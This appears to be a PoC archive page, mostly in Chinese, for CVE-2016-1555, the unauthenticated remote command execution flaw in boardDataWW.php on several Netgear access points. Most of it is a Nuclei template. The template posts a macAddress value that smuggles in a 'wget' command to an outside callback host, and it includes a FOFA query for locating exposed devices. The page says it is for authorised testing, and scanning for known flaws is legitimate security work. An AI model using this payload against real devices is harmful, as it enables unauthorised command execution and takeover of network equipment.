---
title: 'netgear-boarddataww-rce: Netgear Devices boardDataWW.php - Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: netgear
product: Netgear
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/iot/netgear-boarddataww-rce.yaml
biupoc_url: https://poc.biu.life/ti/A2MuAknnlWUXR0CxbDQrDgWhg3b6ZS_w99He-1miFTCGMRaXUQe4lLYb4WqiJrYkEUCCAFBfmvMBmN-AqCvYRCkv0TTAJ17Dr_YUXIcOM7rlvrN7TelkNwxnodvDkQAKnPs
references:
- https://www.rapid7.com/db/modules/exploit/linux/http/netgear_unauth_exec/
- https://nvd.nist.gov/vuln/detail/CVE-2016-1555
- https://www.exploit-db.com/exploits/45909
- https://github.com/advisories/GHSA-rfrg-rcwf-93m5
- https://www.exploit-db.com/exploits/50069
- https://kb.netgear.com/30480/CVE-2016-1555-Notification
- https://pentest-tools.com/vulnerabilities-exploits/netgear-devices-rce-vulnerability_14795
- https://packetstormsecurity.com/files/150478/Netgear-Unauthenticated-Remote-Command-Execution.html
- https://www.cve.org/CVERecord?id=CVE-2016-1555
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.8.8
---

# netgear-boarddataww-rce: Netgear Devices boardDataWW.php - Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/A2MuAknnlWUXR0CxbDQrDgWhg3b6ZS_w99He-1miFTCGMRaXUQe4lLYb4WqiJrYkEUCCAFBfmvMBmN-AqCvYRCkv0TTAJ17Dr_YUXIcOM7rlvrN7TelkNwxnodvDkQAKnPs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Netgear
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

boardDataWW.php in Netgear WN604 before 3.3.3 and WN802Tv2, WNAP210v2, WNAP320, WNDAP350, WNDAP360, and WNDAP660 before 3.5.5.0 allow remote attackers to execute arbitrary commands.

## PoC

```yaml
id: netgear-boarddataww-rce

info:
  name: Netgear Devices boardDataWW.php - Remote Command Execution
  author: pussycat0x
  severity: critical
  description: |
    boardDataWW.php in Netgear WN604 before 3.3.3 and WN802Tv2, WNAP210v2, WNAP320, WNDAP350, WNDAP360, and WNDAP660 before 3.5.5.0 allow remote attackers to execute arbitrary commands.
  reference:
    - https://github.com/wy876/POC/blob/main/Netgear%E8%B7%AF%E7%94%B1%E5%99%A8boardDataWW.php%E5%AD%98%E5%9C%A8RCE%E6%BC%8F%E6%B4%9E.md
    - https://github.com/gobysec/GobyVuls/blob/master/Netgear_Devices_boardDataWW.php_Unauthenticated_Remote_Command_Execution.md
  metadata:
    verified: true
    max-request: 1
    fofa-query: title=="Netgear"
  tags: rce,netgear,iot,unauth,vuln

http:
  - raw:
      - |
        POST /boardDataWW.php HTTP/1.1
        Host: {{Hostname}}
        Accept: */*
        Content-Type: application/x-www-form-urlencoded

        macAddress=112233445566%3Bwget+http%3A%2F%2F{{interactsh-url}}%23&reginfo=0&writeData=Submit

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol
        words:
          - "http"

      - type: word
        part: body
        words:
          - "<title>Netgear</title>"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100b4f56ad93f45d6f9f6570f0305ec753866baf3e05b4ab74d54b403fa3f693c09022071b18b8fdec818bff230c5ba4168516f9a2867c0a081f8022cbdee2091a2a54e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_netgear-boarddataww-rce-netgear-devices-boarddataww-php-remote-command-execution.yaml`](../../pocs/2025/2025_netgear-boarddataww-rce-netgear-devices-boarddataww-php-remote-command-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/iot/netgear-boarddataww-rce.yaml
- https://www.rapid7.com/db/modules/exploit/linux/http/netgear_unauth_exec/
- https://nvd.nist.gov/vuln/detail/CVE-2016-1555
- https://www.exploit-db.com/exploits/45909
- https://github.com/advisories/GHSA-rfrg-rcwf-93m5
- https://www.exploit-db.com/exploits/50069
- https://kb.netgear.com/30480/CVE-2016-1555-Notification
- https://pentest-tools.com/vulnerabilities-exploits/netgear-devices-rce-vulnerability_14795
- https://packetstormsecurity.com/files/150478/Netgear-Unauthenticated-Remote-Command-Execution.html
- https://www.cve.org/CVERecord?id=CVE-2016-1555
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.8.8
